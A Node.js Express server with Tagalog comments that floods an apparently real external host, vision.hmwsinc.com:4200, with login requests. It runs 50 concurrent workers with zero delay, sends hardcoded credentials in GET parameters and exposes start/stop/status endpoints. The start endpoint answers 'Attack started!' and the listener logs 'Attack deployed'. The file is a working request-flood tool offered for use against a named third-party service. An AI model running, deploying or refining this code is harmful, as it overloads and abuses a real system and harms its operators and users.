import http from 'node:http';
import https from 'node:https';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import express from 'express';
import axios from 'axios';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = process.env.PORT || 3000;
const BASE_URL = 'https://vision.hmwsinc.com:4200';

const HARDCODED_USERNAME = 'jr';
const HARDCODED_PASSWORD = '123456789';

// OPTIMIZATION: Mas mataas na concurrency para sa Render
const REQUEST_DELAY_MS = 0; 
const CONCURRENCY = 50; 

const httpClient = axios.create({
  baseURL: BASE_URL,
  timeout: 10000,
  // Keep-alive ay kritikal para hindi mag-close ang connection sa bawat request
  httpAgent: new http.Agent({ keepAlive: true, maxSockets: 100 }),
  httpsAgent: new https.Agent({ keepAlive: true, maxSockets: 100 }),
  headers: {
    'Accept': 'application/json, text/plain, */*',
    'X-Requested-With': 'XMLHttpRequest',
  },
});

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Optimized: Mas mabilis na string manipulation
function buildCookieString(responseHeaders) {
  const setCookieList = responseHeaders?.['set-cookie'];
  if (!setCookieList) return '';
  return setCookieList.map(c => c.split(';')[0].trim()).join('; ');
}

// Optimized: Mas mabilis na evaluation gamit ang Set para sa lookup
function evaluateLoginResult(payload, httpStatus) {
  if (httpStatus < 200 || httpStatus >= 300) return false;
  if (typeof payload === 'boolean') return payload;

  if (typeof payload === 'string') {
    const normalized = payload.toLowerCase();
    const failures = new Set(['invalid', 'fail', 'failed', 'incorrect', 'error', 'unauthorized', 'denied']);
    if ([...failures].some(word => normalized.includes(word))) return false;
    return true; 
  }

  if (payload && typeof payload === 'object') {
    if (payload.success === false || payload.error) return false;
    if (payload.success === true || payload.token) return true;
  }
  return true;
}

async function requestLogin() {
  return await httpClient.get('/api/login', {
    params: { user: HARDCODED_USERNAME, pass: HARDCODED_PASSWORD, _t: Date.now() },
    headers: { 'Cache-Control': 'no-cache' },
  });
}

async function fetchRootHtml(cookieString) {
  await httpClient.get('/', {
    params: { _t: Date.now() },
    headers: { Cookie: cookieString },
    responseType: 'text',
  });
}

const loopState = {
  running: false,
  stopRequested: false,
  statusText: 'Idle',
  totalAttempts: 0,
  totalSuccess: 0,
  totalFailed: 0,
  startedAt: null,
};

async function runWorker() {
  while (!loopState.stopRequested) {
    loopState.totalAttempts++;
    try {
      const res = await requestLogin();
      const isValid = evaluateLoginResult(res.data, res.status);
      
      if (isValid) {
        // Optional: Alisin ito kung gusto mo ng maximum speed (login lang ang mahalaga)
        await fetchRootHtml(buildCookieString(res.headers)).catch(() => {});
        loopState.totalSuccess++;
      } else {
        loopState.totalFailed++;
      }
    } catch (err) {
      loopState.totalFailed++;
    }
    if (REQUEST_DELAY_MS > 0) await new Promise(r => setTimeout(r, REQUEST_DELAY_MS));
  }
}

app.post('/api/start-loop', (req, res) => {
  if (loopState.running) return res.status(409).json({ ok: false, error: 'Running already' });
  
  loopState.running = true;
  loopState.stopRequested = false;
  loopState.statusText = 'Running';
  loopState.startedAt = new Date().toISOString();
  
  // Fire and forget: hindi nito hihintayin matapos ang loop bago mag-respond ang API
  (async () => {
    const workers = Array.from({ length: CONCURRENCY }, () => runWorker());
    await Promise.all(workers);
    loopState.running = false;
  })();

  res.json({ ok: true, message: 'Attack started!' });
});

app.post('/api/stop-loop', (req, res) => {
  loopState.stopRequested = true;
  res.json({ ok: true, message: 'Stopping loop...' });
});

app.get('/api/status', (req, res) => {
  res.json({ ...loopState });
});

app.listen(PORT, () => console.log(`Attack deployed on port ${PORT}`));
